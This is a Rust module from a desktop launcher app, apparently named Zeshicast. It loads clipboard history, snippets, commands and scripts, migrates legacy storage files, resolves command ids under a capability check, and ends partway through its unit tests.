use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::io;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

use crate::action::{
    Action, ActionFormCommand, ActionKind, ActionRisk, ExecutionDecision, ExecutionPolicy,
    ExecutionRequest, ExecutionTicket, Outcome, ProcessCommand, SecondaryAction,
    SecondaryActionKind, ShellCommand, execute,
};
use crate::config::{
    EntryKey, home_dir, load_aliases, load_disabled, load_frequencies, load_lines, load_pins,
    load_preferences, load_preferences_with_backup, normalize_alias, read_aliases, read_disabled,
    read_pins, save_aliases, save_disabled, save_pins, update_stored, write_preferences,
};
use crate::extensions::{ExtensionManifest, load_extension_manifests};
use crate::placeholders::{PlaceholderContext, expand_placeholders, expand_placeholders_shell};
use crate::search::apps::{AppEntry, application_dirs, load_apps};
use crate::search::clipboard::load_clipboard_history;
use crate::search::commands::{
    CommandEntry, capability_denial, load_command_entries, load_extension_command_entries,
};
use crate::search::file_index;
use crate::search::files::{Excludes, FileEntry, default_roots};
use crate::search::named_values::{NamedValue, load_named_values};
use crate::search::scripts::{ScriptEntry, load_extension_script_entries, load_script_entries};
use crate::search::snapshot::SearchData;
pub use crate::services::clipboard_store::*;
use crate::services::storage;
use crate::services::text_input::{is_wtype_available, paste_via_wtype, type_text_via_wtype};
use std::sync::Arc;

#[cfg(any(feature = "gui", test))]
pub(crate) mod apps_refresh;
mod clipboard;
mod extensions;
mod launch;
#[cfg(feature = "gui")]
pub use self::extensions::ExtensionDetail;
mod preferences;
mod snippets;

#[cfg(test)]
use self::launch::enter_pastes_value;
#[cfg(feature = "gui")]
pub use self::launch::{PasteOutcome, SecondaryOutcome};
pub use self::preferences::PreferenceEffect;
/// Re-exported for the preferences UI, which validates before committing.
#[cfg(feature = "gui")]
pub(crate) use self::preferences::validated_preference_value;
use self::preferences::{load_calc_history, preference_script_dirs};
pub(crate) use crate::config::preference_enabled_value;

pub(crate) use crate::search::calculator::CalcHistoryEntry;

#[derive(Debug, Clone)]
pub struct Zeshicast {
    pub(crate) apps: Arc<Vec<AppEntry>>,
    pub(crate) quicklinks: Vec<NamedValue>,
    pub(crate) snippets: Arc<Vec<NamedValue>>,
    pub(crate) commands: Arc<Vec<CommandEntry>>,
    pub(crate) scripts: Arc<Vec<ScriptEntry>>,
    pub(crate) clipboard_history: Vec<String>,
    pub(crate) clipboard_timestamps: HashMap<String, i64>,
    pub(crate) calc_history: Vec<CalcHistoryEntry>,
    pub(crate) preferences: Arc<HashMap<String, String>>,
    /// `false` when `preferences.toml` could not be parsed at startup: the file
    /// is never overwritten until the user fixes it (M-10).
    pub(crate) preferences_writable: bool,
    pub(crate) aliases: HashMap<String, String>,
    pub(crate) pins: HashSet<String>,
    /// Commands, scripts and binaries switched off in the Extensions view.
    pub(crate) disabled: HashSet<EntryKey>,
    pub(crate) recent: Vec<String>,
    pub(crate) frequencies: Arc<HashMap<String, u32>>,
    pub(crate) extensions: Arc<Vec<ExtensionManifest>>,
    /// Shared with every search snapshot; replaced whole when the index
    /// changes, so a snapshot never copies 10k entries (Q6.1).
    pub(crate) files: Arc<Vec<FileEntry>>,
    /// Set when clipboard history or snippets could not be decrypted
    /// (Q6.3); the UI shows it once, the CLI prints it.
    pub(crate) storage_error: Option<String>,
    /// R1.11: the error was a key store that cannot answer yet (locked or
    /// unreachable keyring, I/O), so reading again later may succeed.
    pub(crate) storage_error_retryable: bool,
    pub(crate) config_dir: PathBuf,
}

#[derive(Debug, Clone)]
pub struct SnippetSummary {
    pub id: i64,
    pub name: String,
    pub prefix: String,
    pub preview: String,
    pub value: String,
    pub tags: Vec<String>,
}

fn migrate_legacy_storage_if_needed(config_dir: &Path) {
    // R1.10: guarded by a marker, not by "the table is empty": after Clear
    // history or deleting the last snippet an empty table must not resurrect
    // the legacy text files.
    if storage::legacy_migrated(config_dir) {
        return;
    }
    let mut failed = false;

    if !storage::clipboard_has_data(config_dir) {
        let legacy = load_clipboard_history(&config_dir.join("clipboard.txt"));
        if !legacy.is_empty() {
            match storage::migrate_clipboard(config_dir, &legacy) {
                Ok(()) => retire_legacy_file(config_dir, "clipboard.txt"),
                Err(error) => {
                    failed = true;
                    log::warn!("could not migrate the legacy clipboard history: {error}");
                }
            }
        }
    }
    if !storage::usage_has_data(config_dir) {
        let recent_legacy = load_lines(&config_dir.join("recent.txt"))
            .into_iter()
            .map(|l| l.to_lowercase())
            .collect::<Vec<_>>();
        let freq_legacy = load_frequencies(&config_dir.join("frequencies.txt"));
        if !recent_legacy.is_empty() {
            match storage::migrate_usage(config_dir, &recent_legacy, &freq_legacy) {
                Ok(()) => {
                    retire_legacy_file(config_dir, "recent.txt");
                    retire_legacy_file(config_dir, "frequencies.txt");
                }
                Err(error) => {
                    failed = true;
                    log::warn!("could not migrate the legacy usage history: {error}");
                }
            }
        }
    }
    if !storage::snippet_has_data(config_dir) {
        let legacy = load_named_values(&config_dir.join("snippets.txt"));
        if !legacy.is_empty() {
            let entries: Vec<(String, String, Vec<String>)> = legacy
                .into_iter()
                .map(|item| (item.name, item.value, item.tags))
                .collect();
            match storage::migrate_snippets(config_dir, &entries) {
                Ok(()) => retire_legacy_file(config_dir, "snippets.txt"),
                Err(error) => {
                    failed = true;
                    log::warn!("could not migrate the legacy snippets: {error}");
                }
            }
        }
    }
    if !failed && let Err(error) = storage::mark_legacy_migrated(config_dir) {
        log::warn!("could not record the legacy migration: {error}");
    }
}

/// R1.10: a legacy file that was imported stops being a source (`*.migrated`).
/// These files were written world-readable (0644); tell the owner so they can
/// delete the leftover by hand.
fn retire_legacy_file(config_dir: &Path, name: &str) {
    let source = config_dir.join(name);
    if !source.exists() {
        return;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        if let Ok(metadata) = std::fs::metadata(&source) {
            let mode = metadata.permissions().mode() & 0o777;
            if mode & 0o077 != 0 {
                log::warn!(
                    "legacy {} was readable by other users ({mode:o}); it was migrated and renamed to {name}.migrated — remove it by hand",
                    source.display()
                );
            }
        }
    }
    let target = config_dir.join(format!("{name}.migrated"));
    if let Err(error) = std::fs::rename(&source, &target) {
        log::warn!("could not rename {}: {error}", source.display());
    }
}

struct LoadedClipboardAndUsage {
    history: Vec<String>,
    timestamps: HashMap<String, i64>,
    recent: Vec<String>,
    frequencies: HashMap<String, u32>,
    /// Why the clipboard history could not be read (Q6.3: key lost).
    error: Option<String>,
    /// Whether the failure was a key store that cannot answer yet.
    retryable: bool,
}

fn load_clipboard_and_usage(
    config_dir: &Path,
    preferences: &HashMap<String, String>,
) -> LoadedClipboardAndUsage {
    let clipboard_retention = clipboard_retention_value(preferences);
    let (clip_rows, error, retryable) =
        match storage::clipboard_load_with_limit(config_dir, clipboard_retention) {
            Ok(rows) => (rows, None, false),
            Err(error) => {
                let retryable = storage::error_is_key_unavailable(&error);
                (Vec::new(), Some(error.to_string()), retryable)
            }
        };
    let history: Vec<String> = clip_rows.iter().map(|(t, _)| t.clone()).collect();
    let timestamps: HashMap<String, i64> = clip_rows.into_iter().collect();
    // An unreadable history is not an empty one: pruning against it would
    // delete every cached image the (encrypted) rows still point to.
    if error.is_none()
        && let Err(error) = prune_clipboard_image_cache(&history)
    {
        log::warn!("could not prune the clipboard image cache: {error}");
    }

    let recent = storage::usage_recent(config_dir, 50);
    let frequencies = storage::usage_frequencies(config_dir);

    LoadedClipboardAndUsage {
        history,
        timestamps,
        recent,
        frequencies,
        error,
        retryable,
    }
}

/// Snippets as loaded for a start: the plaintext file only while no legacy
/// migration happened, and the key error (with whether retrying can help)
/// kept separate from the rows.
struct LoadedSnippets {
    snippets: Vec<NamedValue>,
    error: Option<String>,
    retryable: bool,
}

fn load_snippets(config_dir: &Path) -> LoadedSnippets {
    if !storage::snippet_has_data(config_dir) {
        let snippets = if storage::legacy_migrated(config_dir) {
            Vec::new()
        } else {
            load_named_values(&config_dir.join("snippets.txt"))
        };
        return LoadedSnippets {
            snippets,
            error: None,
            retryable: false,
        };
    }
    match storage::snippets_load(config_dir) {
        Ok(records) => {
            for record in &records {
                snippets::warn_bad_date_formats(&record.title, &record.content);
            }
            LoadedSnippets {
                snippets: records
                    .into_iter()
                    .map(|record| NamedValue {
                        name: record.title,
                        value: record.content,
                        tags: record.tags,
                        id: Some(record.id),
                        prefix: record.prefix,
                    })
                    .collect(),
                error: None,
                retryable: false,
            }
        }
        Err(error) => LoadedSnippets {
            snippets: Vec::new(),
            retryable: storage::error_is_key_unavailable(&error),
            error: Some(error.to_string()),
        },
    }
}

fn load_commands_and_scripts(
    config_dir: &Path,
    script_dirs: &[PathBuf],
    extensions: &[ExtensionManifest],
) -> (Vec<CommandEntry>, Vec<ScriptEntry>) {
    let mut commands = load_command_entries(&config_dir.join("commands"));
    commands.extend(load_extension_command_entries(extensions));
    let mut scripts = load_script_entries(script_dirs);
    scripts.extend(load_extension_script_entries(extensions));
    (commands, scripts)
}

/// A runnable entry and its stable id (Q1.5).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandRef {
    /// `<kind>/<slug>`, see [`crate::deeplink::command_id`].
    pub id: String,
    pub kind: String,
    pub category: String,
    pub name: String,
}

#[derive(Debug, Clone)]
pub struct CommandSummary {
    pub kind: String,
    pub name: String,
    pub category: String,
    pub description: String,
    pub keyword: Option<String>,
    pub icon_name: String,
    pub tags: Vec<String>,
    pub permissions: Vec<String>,
    pub capabilities: Vec<String>,
    pub extension: Option<ExtensionSummary>,
    /// Switched on by the user (`disabled.txt`).
    pub enabled: bool,
    /// Cannot run at all: a capability is missing.
    pub blocked: bool,
}

impl CommandSummary {
    #[cfg(feature = "gui")]
    pub(crate) fn key(&self) -> EntryKey {
        let extension = self.extension.as_ref().map(|e| e.id.as_str());
        EntryKey::new(extension, &self.kind, &self.name)
    }

    pub fn extension_group(&self) -> String {
        self.extension
            .as_ref()
            .map(|extension| extension.name.clone())
            .unwrap_or_else(|| "Built-in".to_string())
    }

    pub fn extension_detail(&self) -> String {
        self.extension
            .as_ref()
            .map(|extension| format!("{}@{}", extension.id, extension.version))
            .unwrap_or_else(|| "legacy command directories".to_string())
    }
}

/// Extension Browser order: by extension, then kind, then name.
pub fn sort_command_summaries(summaries: &mut [CommandSummary]) {
    summaries.sort_by(|a, b| {
        a.extension_group()
            .cmp(&b.extension_group())
            .then(a.kind.cmp(&b.kind))
            .then(a.name.cmp(&b.name))
    });
}

#[derive(Debug, Clone)]
pub struct ExtensionSummary {
    pub id: String,
    pub name: String,
    pub version: String,
    pub capabilities: Vec<String>,
}

impl ExtensionSummary {
    pub(crate) fn from_origin(origin: &crate::extensions::ExtensionOrigin) -> Self {
        Self {
            id: origin.id.clone(),
            name: origin.name.clone(),
            version: origin.version.clone(),
            capabilities: origin.capabilities.clone(),
        }
    }
}

impl Zeshicast {
    pub fn load() -> Self {
        Self::load_inner(true)
    }

    /// Like `load`, but skips the (potentially slow) filesystem index so the GUI
    /// can present its window without blocking on a `$HOME` walk. Pair with
    /// [`build_file_index`](Self::build_file_index) +
    /// [`set_file_index`](Self::set_file_index) to fill it in on a worker thread.
    ///
    /// R4.2: this is the GUI's model, so clipboard copies and `usage` rows
    /// are queued to the storage worker from here on instead of waited for
    /// on the GTK main thread (`--cmd` lookups load it too, but write
    /// nothing). A process without the daemon queues too: the GTK shutdown
    /// hook flushes the queue before it exits (M1).
    #[cfg(feature = "gui")]
    pub(crate) fn load_deferred_files() -> Self {
        let app = Self::load_inner(false);
        storage::queue_history_writes(&app.config_dir);
        app
    }

    /// Load the stored file index (or build it), publish it, then keep it
    /// live with inotify until `publish` returns `false` (Q6.1). Blocks: run
    /// it on a worker thread.
    #[cfg(feature = "gui")]
    pub(crate) fn run_file_index(&self) -> impl FnOnce(file_index::Publish) + Send + 'static {
        let config_dir = self.config_dir.clone();
        let excludes = self.file_excludes();
        move |publish| {
            let index = crate::trace::timed("file index", || {
                file_index::load_or_build(&config_dir, default_roots(&home_dir()), excludes)
            });
            if publish(Arc::new(index.snapshot())) {
                file_index::watch_forever(&config_dir, index, publish);
            }
        }
    }

    /// Install a filesystem index built elsewhere (see `run_file_index`).
    #[cfg(feature = "gui")]
    pub(crate) fn set_file_index(&mut self, files: Arc<Vec<FileEntry>>) {
        self.files = files;
    }

    fn file_excludes(&self) -> Excludes {
        Excludes::parse(
            self.preferences
                .get("files_exclude")
                .map(String::as_str)
                .unwrap_or_default(),
            &home_dir(),
        )
    }

    fn load_inner(index_files: bool) -> Self {
        let home = home_dir();
        let config_dir = home.join(".config/zeshicast");
        let preferences_path = config_dir.join("preferences.toml");
        let (preferences, preferences_writable) = load_preferences_with_backup(&preferences_path);
        let script_dirs = preference_script_dirs(&preferences, &config_dir);
        let extensions = load_extension_manifests(&config_dir);
        crate::audit::init(&config_dir);

        migrate_legacy_storage_if_needed(&config_dir);
        let storage_data = crate::trace::timed("clipboard and usage load", || {
            load_clipboard_and_usage(&config_dir, &preferences)
        });
        let (commands, scripts) = crate::trace::timed("commands and scripts load", || {
            load_commands_and_scripts(&config_dir, &script_dirs, &extensions)
        });
        let calc_history = load_calc_history(&config_dir.join("calc_history.json"));

        let loaded_snippets = load_snippets(&config_dir);
        let snippets = loaded_snippets.snippets;
        let mut storage_error_retryable = storage_data.retryable;
        let mut storage_error = storage_data.error.clone();
        if let Some(error) = loaded_snippets.error {
            if storage_error.is_none() {
                storage_error_retryable = loaded_snippets.retryable;
            }
            storage_error.get_or_insert(error);
        }
        if let Some(error) = &storage_error {
            log::error!("{error}");
        }

        let apps = crate::trace::timed("apps load", || load_apps(&application_dirs(&home)));

        let mut app = Self {
            apps: Arc::new(apps),
            quicklinks: load_named_values(&config_dir.join("quicklinks.txt")),
            snippets: Arc::new(snippets),
            commands: Arc::new(commands),
            scripts: Arc::new(scripts),
            clipboard_history: storage_data.history,
            clipboard_timestamps: storage_data.timestamps,
            calc_history,
            preferences: Arc::new(preferences),
            preferences_writable,
            aliases: load_aliases(&config_dir.join("aliases.txt")),
            pins: load_pins(&config_dir.join("pins.txt")),
            disabled: load_disabled(&config_dir.join("disabled.txt")),
            recent: storage_data.recent,
            frequencies: Arc::new(storage_data.frequencies),
            extensions: Arc::new(extensions),
            files: Arc::new(Vec::new()),
            storage_error,
            storage_error_retryable,
            config_dir,
        };
        if index_files {
            // The CLI: read the stored index (or build it once), no watcher.
            let index = crate::trace::timed("file index", || {
                file_index::load_or_build(
                    &app.config_dir,
                    default_roots(&home),
                    app.file_excludes(),
                )
            });
            app.files = Arc::new(index.snapshot());
        }
        app
    }

    /// Why clipboard history or snippets could not be read, if they could
    /// not (Q6.3).
    pub fn storage_error(&self) -> Option<&str> {
        self.storage_error.as_deref()
    }

    /// R1.11: whether the storage error is one that can clear on its own
    /// (the key store was locked or unreachable) and so is worth retrying.
    pub fn storage_is_retryable(&self) -> bool {
        self.storage_error.is_some() && self.storage_error_retryable
    }

    /// R1.11: reads the history and snippets again after a retryable
    /// failure; when the key store answers, they are swapped in and the
    /// error is cleared. Returns whether the data became readable.
    pub fn retry_storage_if_unavailable(&mut self) -> bool {
        if !self.storage_is_retryable() {
            return false;
        }
        // M4: the key store is asked afresh, not answered from a failure
        // remembered within the last seconds: the user may just have
        // unlocked the keyring and opened the palette to see the history.
        crate::services::db_key::forget_unavailable(&self.config_dir);
        let storage_data = load_clipboard_and_usage(&self.config_dir, &self.preferences);
        let loaded_snippets = load_snippets(&self.config_dir);
        let mut error = storage_data.error.clone();
        let mut retryable = storage_data.retryable;
        if let Some(snippet_error) = loaded_snippets.error {
            if error.is_none() {
                retryable = loaded_snippets.retryable;
            }
            error.get_or_insert(snippet_error);
        }
        if storage_data.error.is_none() {
            self.clipboard_history = storage_data.history;
            self.clipboard_timestamps = storage_data.timestamps;
        }
        if error.is_none() {
            self.snippets = Arc::new(loaded_snippets.snippets);
        } else {
            log::warn!(
                "storage is still unavailable: {}",
                error.as_deref().unwrap_or("")
            );
        }
        self.storage_error = error;
        self.storage_error_retryable = retryable;
        self.storage_error.is_none()
    }

    pub fn reload(&mut self) {
        *self = Self::load();
        self.publish_capture_settings();
    }

    /// Writes a preference and then runs the side effects it asked for. This
    /// is the orchestrator: `app::preferences` only validates and persists,
    /// so neither module has to call into the other (D1.2).
    pub fn update_preference(
        &mut self,
        key: String,
        value: String,
    ) -> io::Result<PreferenceEffect> {
        let effect = self.set_preference(key, value)?;
        self.apply_preference_effect(effect)?;
        Ok(effect)
    }

    fn apply_preference_effect(&mut self, effect: PreferenceEffect) -> io::Result<()> {
        if effect.refresh_notification_bodies {
            // Private mode also keeps notification bodies off the disk (Q6.5).
            crate::services::notifications::set_keep_bodies(!self.clipboard_private_mode());
        }
        if effect.prune_clipboard {
            self.enforce_clipboard_retention()?;
        }
        Ok(())
    }

    /// Snapshot of the inputs `search` reads (M-1).
    ///
    /// The palette moves this to a worker thread: `Zeshicast` itself is an
    /// `Rc<RefCell<..>>` shared with the widgets and therefore not `Send`.
    pub(crate) fn search_data(&self) -> SearchData {
        let (commands, scripts, extensions) = self.switched_on();
        SearchData {
            apps: self.apps.clone(),
            quicklinks: self.quicklinks.clone(),
            snippets: self.snippets.clone(),
            commands,
            scripts,
            clipboard_history: crate::search::clipboard::ClipboardSnapshot::shared(
                &self.clipboard_history,
            ),
            preferences: self.preferences.clone(),
            aliases: self.aliases.clone(),
            pins: self.pins.clone(),
            recent: self.recent.clone(),
            frequencies: self.frequencies.clone(),
            // R4.2: built per keystroke on the main thread: the worker's key,
            // never a key file read or a keyring call.
            usage_cipher: storage::usage_cipher(&self.config_dir),
            extensions,
            files: self.files.clone(),
            calc_history: self.calc_history.clone(),
        }
    }

    pub fn search(&self, query: &str) -> Vec<Action> {
        self.search_data().search(query)
    }

    /// Commands and scripts addressable by id (Q1.5), in `list_commands`
    /// order. Switched-off ones are not addressable.
    pub fn command_refs(&self) -> Vec<CommandRef> {
        self.list_commands()
            .into_iter()
            .filter(|summary| summary.enabled)
            .map(|summary| CommandRef {
                id: crate::deeplink::command_id(&summary.kind, &summary.name),
                kind: summary.kind,
                category: summary.category,
                name: summary.name,
            })
            .collect()
    }

    /// The id of the command or script behind a result row, when exactly one
    /// entry has that name and category (an ambiguous id could not be run).
    pub fn command_ref_for(&self, action: &Action) -> Option<CommandRef> {
        let refs = self.command_refs();
        let entry = refs
            .iter()
            .find(|entry| entry.name == action.title && entry.category == action.category)?;
        let unique = refs.iter().filter(|other| other.id == entry.id).count() == 1;
        unique.then(|| entry.clone())
    }

    /// Resolve `id` to its entry and to the action Enter would run for it.
    ///
    /// The action comes from the entry's own provider, so the capability
    /// ceiling, argument forms and risk classes apply exactly as when the row
    /// is picked by hand. Unknown and ambiguous ids are errors, never a best guess.
    pub fn resolve_command(&self, id: &str) -> Result<(CommandRef, Action), String> {
        let mut matches = self
            .command_refs()
            .into_iter()
            .filter(|entry| entry.id == id);
        let entry = matches.next().ok_or_else(|| self.missing_command(id))?;
        if matches.next().is_some() {
            return Err(format!(
                "command id `{id}` is ambiguous: rename one of the entries"
            ));
        }
        let action = self
            .search_data()
            .entry_action(&entry.kind, &entry.category, &entry.name)
            .ok_or_else(|| format!("command `{}` is not available right now", entry.name))?;
        Ok((entry, action))
    }

    /// Why no enabled entry answers to `id`.
    fn missing_command(&self, id: &str) -> String {
        let switched_off = self.list_commands().iter().any(|summary| {
            !summary.enabled && crate::deeplink::command_id(&summary.kind, &summary.name) == id
        });
        if switched_off {
            format!("command `{id}` is switched off; turn it on in the Extensions view")
        } else {
            format!("unknown command id `{id}` (see --cmd list)")
        }
    }

    pub fn list_commands(&self) -> Vec<CommandSummary> {
        let mut summaries = self
            .commands
            .iter()
            .map(|e| CommandSummary {
                kind: "Command".to_string(),
                name: e.name.clone(),
                category: e.category.clone(),
                description: e.description.clone(),
                keyword: e.keyword.clone(),
                icon_name: e.icon_name.clone(),
                tags: e.tags.clone(),
                permissions: e.permissions.clone(),
                capabilities: e
                    .capabilities
                    .iter()
                    .map(|capability| capability.label().to_string())
                    .collect(),
                extension: e.origin.as_ref().map(ExtensionSummary::from_origin),
                enabled: self.is_entry_enabled(&EntryKey::new(
                    e.origin.as_ref().map(|origin| origin.id.as_str()),
                    "Command",
                    &e.name,
                )),
                blocked: capability_denial(e).is_some(),
            })
            .collect::<Vec<_>>();

        summaries.extend(self.scripts.iter().map(|script| {
            CommandSummary {
                kind: "Script".to_string(),
                name: script.title.clone(),
                category: "Script".to_string(),
                description: script.description.clone(),
                keyword: None,
                icon_name: script.icon.clone(),
                tags: Vec::new(),
                permissions: script
                    .origin
                    .as_ref()
                    .map(|origin| origin.capabilities.clone())
                    .unwrap_or_default(),
                capabilities: script
                    .origin
                    .as_ref()
                    .map(|origin| origin.capabilities.clone())
                    .unwrap_or_default(),
                extension: script.origin.as_ref().map(ExtensionSummary::from_origin),
                enabled: self.is_entry_enabled(&EntryKey::new(
                    script.origin.as_ref().map(|origin| origin.id.as_str()),
                    "Script",
                    &script.title,
                )),
                blocked: script.origin.is_some() && !script.has_shell_capability(),
            }
        }));

        sort_command_summaries(&mut summaries);
        summaries
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::action::ActionForm;
    use std::fs;

    fn test_cache_dir(name: &str) -> PathBuf {
        // A fresh parent per call keeps `name` unique without reading the clock;
        // the child itself does not exist yet, as before.
        tempfile::Builder::new()
            .prefix("zeshicast-")
            .tempdir()
            .unwrap()
            .keep()
            .join(name)
    }

    fn image_entry(path: &Path) -> String {
        format!("{CLIPBOARD_IMAGE_PREFIX}{}", path.display())
    }

    pub(crate) fn test_app(config_dir: PathBuf, preferences: HashMap<String, String>) -> Zeshicast {
        Zeshicast {
            apps: Arc::default(),
            quicklinks: Vec::new(),
            snippets: Arc::default(),
            commands: Arc::default(),
            scripts: Arc::default(),
            clipboard_history: Vec::new(),
            clipboard_timestamps: HashMap::new(),
            calc_history: Vec::new(),
            preferences: Arc::new(preferences),
            preferences_writable: true,
            aliases: HashMap::new(),
            pins: HashSet::new(),
            disabled: HashSet::new(),
            recent: Vec::new(),
            frequencies: Arc::default(),
            extensions: Arc::default(),
            files: Arc::new(Vec::new()),
            storage_error: None,
            storage_error_retryable: false,
            config_dir,
        }
    }

    fn command_with(name: &str, permissions: &str) -> crate::search::commands::CommandEntry {
        crate::search::commands::parse_command_entry(&format!(
            "name = \"{name}\"\nmode = \"shell\"\ncommand = \"docker ps\"\n\
             category = \"Docker\"\npermissions = [{permissions}]\n"
        ))
        .expect("valid command")
    }

    fn command(name: &str) -> crate::search::commands::CommandEntry {
        command_with(name, "\"shell\"")
    }

    /// A search for these names found no command: `file …` asks for files,
    /// and one letter is too short for a script.
    #[test]
    fn a_command_is_resolved_whatever_its_name_and_gets_no_argument() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = test_app(dir.path().to_path_buf(), HashMap::new());
        app.commands = ["file backup", "find logs", "Echo"]
            .map(|name| {
                crate::search::commands::parse_command_entry(&format!(
                    "name = \"{name}\"\ncommand = \"echo {{{{query}}}}\"\n\
                     permissions = [\"shell\"]\n"
                ))
                .expect("valid command")
            })
            .to_vec()
            .into();
        let script = dir.path().join("x.sh");
        fs::write(
            &script,
            "#!/bin/sh\n# @raycast.schemaVersion 1\n# @raycast.title x\n",
        )
        .unwrap();
        app.scripts = vec![crate::search::scripts::parse_script_entry(&script).unwrap()].into();

        for id in ["command/file-backup", "command/find-logs", "command/echo"] {
            let (_, action) = app.resolve_command(id).expect(id);
            let ActionKind::Shell(shell) = &action.kind else {
                panic!("{id}: {:?}", action.kind);
            };
            assert_eq!(shell.command, "echo ''", "{id}");
            assert_eq!(action.risk, ActionRisk::Shell, "{id}");
        }
        let (_, action) = app.resolve_command("script/x").expect("one letter");
        assert!(matches!(action.kind, ActionKind::Command(_)));
        assert_eq!(action.risk, ActionRisk::Shell);
    }

    #[test]
    fn search_data_shares_its_snapshots_until_something_changes() {
        let mut app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        app.commands = vec![command("Docker PS")].into();
        let first = app.search_data();
        let second = app.search_data();
        assert!(Arc::ptr_eq(&first.commands, &second.commands));
        assert!(Arc::ptr_eq(&first.apps, &second.apps));
        assert!(Arc::ptr_eq(&first.preferences, &second.preferences));
        assert!(Arc::ptr_eq(&first.frequencies, &second.frequencies));
        assert!(Arc::ptr_eq(&first.snippets, &second.snippets));

        // A mutation copies on write: the old snapshot is untouched.
        Arc::make_mut(&mut app.preferences).insert("k".to_string(), "v".to_string());
        Arc::make_mut(&mut app.frequencies).insert("docker ps".to_string(), 1);
        let third = app.search_data();
        assert!(!Arc::ptr_eq(&first.preferences, &third.preferences));
        assert!(!Arc::ptr_eq(&first.frequencies, &third.frequencies));
        assert!(first.preferences.is_empty());
        assert_eq!(third.preferences.get("k").map(String::as_str), Some("v"));
        assert!(Arc::ptr_eq(&first.commands, &third.commands));
    }

    #[test]
    fn command_ids_resolve_to_the_action_search_would_run() {
        let mut app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        app.commands = vec![command("Docker PS"), command("Docker Images")].into();

        let ids: Vec<String> = app
            .command_refs()
            .into_iter()
            .map(|entry| entry.id)
            .collect();
        assert!(ids.contains(&"command/docker-ps".to_string()), "{ids:?}");

        let (entry, action) = app.resolve_command("command/docker-ps").expect("resolves");
        assert_eq!(entry.name, "Docker PS");
        assert_eq!(action.title, "Docker PS");
        assert_eq!(action.category, "Docker");
        // Same gate as a hand-picked row: a command asks before it runs.
        assert!(
            action.risk.requires_confirmation(),
            "{:?} {:?}",
            action.kind,
            action.risk
        );
    }

    #[test]
    fn a_command_id_cannot_bypass_the_capability_ceiling() {
        let mut app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        app.commands = vec![command_with("Docker PS", "")].into();

        // Without the `shell` permission the row is blocked; resolving it by
        // id hands back that same blocked row, not a runnable one.
        let (_, action) = app.resolve_command("command/docker-ps").expect("resolves");
        assert!(matches!(action.kind, ActionKind::None), "{:?}", action.kind);
    }

    #[test]
    fn unknown_and_ambiguous_command_ids_are_errors() {
        let mut app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        app.commands = vec![command("Docker PS"), command("docker-ps")].into();

        let unknown = app.resolve_command("command/nope").expect_err("unknown id");
        assert!(unknown.contains("--cmd list"), "{unknown}");
        let ambiguous = app
            .resolve_command("command/docker-ps")
            .expect_err("two entries share the slug");
        assert!(ambiguous.contains("ambiguous"), "{ambiguous}");
    }

    #[test]
    fn hotkey_binding_is_offered_for_commands_with_a_unique_id() {
        let offers = |app: &Zeshicast, action: &Action| {
            app.available_secondary_actions(action)
                .iter()
                .any(|secondary| secondary.kind == SecondaryActionKind::CopyHotkeyBinding)
        };

        let mut app = test_app(PathBuf::from("/tmp/zeshicast-test"), HashMap::new());
        app.commands = vec![command("Docker PS")].into();
        let (_, row) = app.resolve_command("command/docker-ps").expect("resolves");
        assert!(offers(&app, &row));
        assert_eq!(
            app.command_ref_for(&row).map(|entry| entry.id),
            Some("command/docker-ps".to_string())
        );
        assert!(!offers(&app, &copy_row("Clipboard")));

        // Two entries share the slug: `--cmd run` would refuse, so no binding.
        app.commands = vec![command("Docker PS"), command("docker-ps")].into();
        assert!(!offers(&app, &row));
    }

    #[test]
    fn hints_cycle_then_stop() {
        use self::preferences::{LAUNCHER_HINTS, MAX_HINT_SHOWS, hint_for};

        assert_eq!(hint_for(0), Some(LAUNCHER_HINTS[0]));
        assert_eq!(
            hint_for(LAUNCHER_HINTS.len() as u32),
            Some(LAUNCHER_HINTS[0]),
            "the list cycles"
        );
        assert!(hint_for(MAX_HINT_SHOWS - 1).is_some());
        assert_eq!(hint_for(MAX_HINT_SHOWS), None);
    }

    #[test]
    fn each_opening_counts_and_the_preference_turns_hints_off() {
        let dir = test_cache_dir("hints");
        fs::create_dir_all(&dir).expect("temp config dir");
        let mut app = test_app(dir.clone(), HashMap::new());

        let first = app.next_launcher_hint();
        let second = app.next_launcher_hint();
        assert!(first.is_some() && second.is_some());
        assert_ne!(first, second, "the next opening shows the next tip");
        assert_eq!(
            fs::read_to_string(dir.join("hints_shown")).ok().as_deref(),
            Some("2")
        );

        fs::write(dir.join("hints_shown"), "999").expect("write count");
        assert_eq!(app.next_launcher_hint(), None, "budget spent");

        let mut off = test_app(
            dir.clone(),
            HashMap::from([("ui_hints".to_string(), "false".to_string())]),
        );
        fs::write(dir.join("hints_shown"), "0").expect("reset count");
        assert_eq!(off.next_launcher_hint(), None);
        assert_eq!(
            fs::read_to_string(dir.join("hints_shown")).ok().as_deref(),
            Some("0"),
            "a disabled tip is not counted"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    fn copy_row(category: &str) -> Action {
        Action::new(category, "hello", ActionKind::Copy("hello".to_string()), 1)
    }

    #[test]
    fn enter_pastes_clipboard_and_snippet_rows_by_default() {
        let preferences = HashMap::new();
        assert!(enter_pastes_value(&preferences, &copy_row("Clipboard")));
        assert!(enter_pastes_value(&preferences, &copy_row("Snippet")));
    }

    #[test]
    fn enter_copies_when_the_preference_says_copy() {
        for value in ["copy", " COPY "] {
            let preferences =
                HashMap::from([("clipboard_enter_action".to_string(), value.to_string())]);
            assert!(
                !enter_pastes_value(&preferences, &copy_row("Clipboard")),
                "{value:?}"
            );
        }
        // Anything else keeps the default instead of disabling paste by typo.
        let preferences =
            HashMap::from([("clipboard_enter_action".to_string(), "paste".to_string())]);
        assert!(enter_pastes_value(&preferences, &copy_row("Snippet")));
    }

    #[test]
    fn enter_never_pastes_other_rows() {
        let preferences = HashMap::new();
        // A calculator result is a Copy action too, but not a text row.
        assert!(!enter_pastes_value(&preferences, &copy_row("Calculator")));
        let url = Action::new(
            "Clipboard",
            "link",
            ActionKind::OpenUrl("https://example.com".to_string()),
            1,
        );
